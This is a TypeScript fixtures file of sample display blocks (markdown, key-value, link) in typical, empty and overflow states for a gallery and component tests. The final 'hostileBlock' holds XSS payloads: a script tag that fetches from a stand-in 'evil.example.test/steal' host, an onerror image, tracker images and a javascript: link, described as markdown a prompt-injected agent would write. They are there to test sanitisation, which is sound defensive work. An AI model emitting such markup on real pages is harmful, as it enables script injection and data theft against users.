import type { AnyBlock, Block } from "@/blocks/blocks";

/** Typed Block data: the gallery draws it, and the component tests reuse it. */
export interface BlockFixture<B extends AnyBlock = Block> {
  /** The state the gallery names it by. */
  state: "typical" | "empty" | "overflow";
  block: B;
}

const longWord = "unbroken".repeat(24);

const longMarkdown = [
  "# A very long note",
  ...Array.from(
    { length: 30 },
    (_, index) =>
      `Paragraph ${String(index + 1)}: the Agent kept reading until the page was long enough to need scrolling, and then it kept going so the card has to cope with every line of it.`,
  ),
  longWord,
  "```\n" + `${longWord}${longWord}` + "\n```",
].join("\n\n");

export const markdownFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "md-typical",
      type: "markdown",
      text: [
        "## Weekly summary",
        "**Two Agents** read 14 pages and wrote 3 notes. See the [changelog](https://example.com/changelog) for the rest.",
        "- Found two broken links\n- ~~Skipped~~ Read the long report\n- [x] Filed the summary",
        "| Page | Words |\n| --- | --- |\n| Intro | 420 |\n| Method | 1310 |",
        "> Nothing needs you this week.",
      ].join("\n\n"),
    },
  },
  { state: "empty", block: { id: "md-empty", type: "markdown", text: "" } },
  {
    state: "overflow",
    block: { id: "md-overflow", type: "markdown", text: longMarkdown },
  },
];

export const keyValueFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "kv-typical",
      type: "key_value",
      items: [
        { key: "Team", value: "hello" },
        { key: "Agent", value: "Researcher" },
        { key: "Cost", value: "$0.04" },
        { key: "Outcome", value: "Finished" },
      ],
    },
  },
  {
    state: "empty",
    block: { id: "kv-empty", type: "key_value", items: [] },
  },
  {
    state: "overflow",
    block: {
      id: "kv-overflow",
      type: "key_value",
      items: [
        { key: `A key with ${longWord}`, value: longWord },
        ...Array.from({ length: 30 }, (_, index) => ({
          key: `Fact ${String(index + 1)}`,
          value: `A value long enough to wrap onto a second line on a phone, number ${String(index + 1)}.`,
        })),
      ],
    },
  },
];

export const linkFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "link-typical",
      type: "link",
      label: "Read the changelog",
      url: "https://example.com/changelog",
    },
  },
  {
    state: "empty",
    block: {
      id: "link-empty",
      type: "link",
      label: "",
      url: "https://example.com",
    },
  },
  {
    state: "overflow",
    block: {
      id: "link-overflow",
      type: "link",
      label: `A label that goes on and on ${longWord} ${longWord}`,
      url: `https://${"deeply.nested.".repeat(8)}example.com/${longWord}?q=${longWord}`,
    },
  },
];

/** A Block of a kind a newer server sends and this app has never heard of. */
export const unknownBlock: AnyBlock = { id: "unknown-1", type: "sparkline" };

/** Where the hostile fixture's outside requests would go. A request there is a failure. */
export const hostileHost = "evil.example.test";

/**
 * Markdown as a prompt-injected Agent would write it: a script, an outside image three
 * ways, and a `javascript:` link. Nothing runs, nothing is fetched, and the link shows as
 * plain text.
 */
export const hostileBlock: Block = {
  id: "md-hostile",
  type: "markdown",
  text: [
    "A normal paragraph before the trouble.",
    `<script>document.title = "hacked"; fetch("https://${hostileHost}/steal")</script>`,
    `<img src="https://${hostileHost}/pixel.png" alt="pixel" onerror="document.title = 'hacked'">`,
    `![tracker](https://${hostileHost}/tracker.png)`,
    "[Click for a prize](javascript:document.title='hacked')",
    `[A real link](https://${hostileHost}/page)`,
  ].join("\n\n"),
};
